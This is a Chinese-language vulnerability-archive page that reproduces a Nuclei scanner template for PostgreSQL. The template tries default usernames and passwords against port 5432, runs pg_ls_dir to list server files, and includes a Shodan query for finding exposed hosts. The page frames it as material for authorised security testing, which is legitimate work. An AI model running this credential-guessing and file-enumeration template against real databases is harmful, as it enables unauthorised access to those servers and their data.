---
title: 'pgsql-file-read: PostgreSQL File Read'
cve: ''
severity: 高危
type: ''
vendor: postgresql
product: PostgreSQL
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-file-read.yaml
biupoc_url: https://poc.biu.life/ti/Jubox35UDJBju0qxhUFUAMP1scmO_RE5O3TnrWiAuNou02-VuKSFFRMh4CRwYWYAdBWgKIhULrZ_HQ
references:
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/projectdiscovery/nuclei-templates/issues/9636
- https://hackviser.com/tactics/pentesting/services/postgresql
- https://stackoverflow.com/questions/22074987/using-pg-read-file-read-file-in-desktop-postgresql
- https://pgpedia.info/p/pg_read_file.html
- https://github.com/Chocapikk/pgread/
- https://www.dbi-services.com/blog/displaying-the-contents-of-a-postgresql-data-file-with-pg_filedump/
- http://shuber.io/reading-from-the-filesystem-with-postgres/
- https://anju-writes.medium.com/postgresql-accessing-external-files-on-db-server-using-non-superuser-79517459cfa2
---

# pgsql-file-read: PostgreSQL File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Jubox35UDJBju0qxhUFUAMP1scmO_RE5O3TnrWiAuNou02-VuKSFFRMh4CRwYWYAdBWgKIhULrZ_HQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PostgreSQL
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Read and list the files within the PostgreSQL database,

## PoC

```yaml
id: pgsql-file-read

info:
  name: PostgreSQL File Read
  author: pussycat0x
  severity: high
  description: |
    Read and list the files within the PostgreSQL database,
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md#postgresql-file-read
  metadata:
    verified: true
    max-request: 8
    shodan-query: "product:\"PostgreSQL\""
  tags: js,network,postgresql,authenticated,enum,discovery
javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      const postgres = require('nuclei/postgres');
      const client = new postgres.PGClient;
      connected =  client.ExecuteQuery(Host, Port, User, Pass, Db, "select pg_ls_dir('./');");
      Export(connected);

    args:
      Host: "{{Host}}"
      Port: 5432
      User: "{{usernames}}"
      Pass: "{{password}}"
      Db: "{{database}}"

    payloads:
      usernames:
        - postgres
        - admin
      password:
        - postgres
        -
        - 123
        - amber
      database:
        - postgres

    attack: clusterbomb

    extractors:
      - type: json
        json:
          - '.Rows[].pg_ls_dir'
# digest: 4a0a00473045022100ee372a3164d2304e4345e7d7f4f9ad48c20030d6f710b6186edcf50fb6d7a58a02204976e5349ee0c01ff85af63e6d9c0cacd3119886bbe22fc777d5a0bdff3316d0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pgsql-file-read-postgresql-file-read.yaml`](../../pocs/2025/2025_pgsql-file-read-postgresql-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-file-read.yaml
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/projectdiscovery/nuclei-templates/issues/9636
- https://hackviser.com/tactics/pentesting/services/postgresql
- https://stackoverflow.com/questions/22074987/using-pg-read-file-read-file-in-desktop-postgresql
- https://pgpedia.info/p/pg_read_file.html
- https://github.com/Chocapikk/pgread/
- https://www.dbi-services.com/blog/displaying-the-contents-of-a-postgresql-data-file-with-pg_filedump/
- http://shuber.io/reading-from-the-filesystem-with-postgres/
- https://anju-writes.medium.com/postgresql-accessing-external-files-on-db-server-using-non-superuser-79517459cfa2
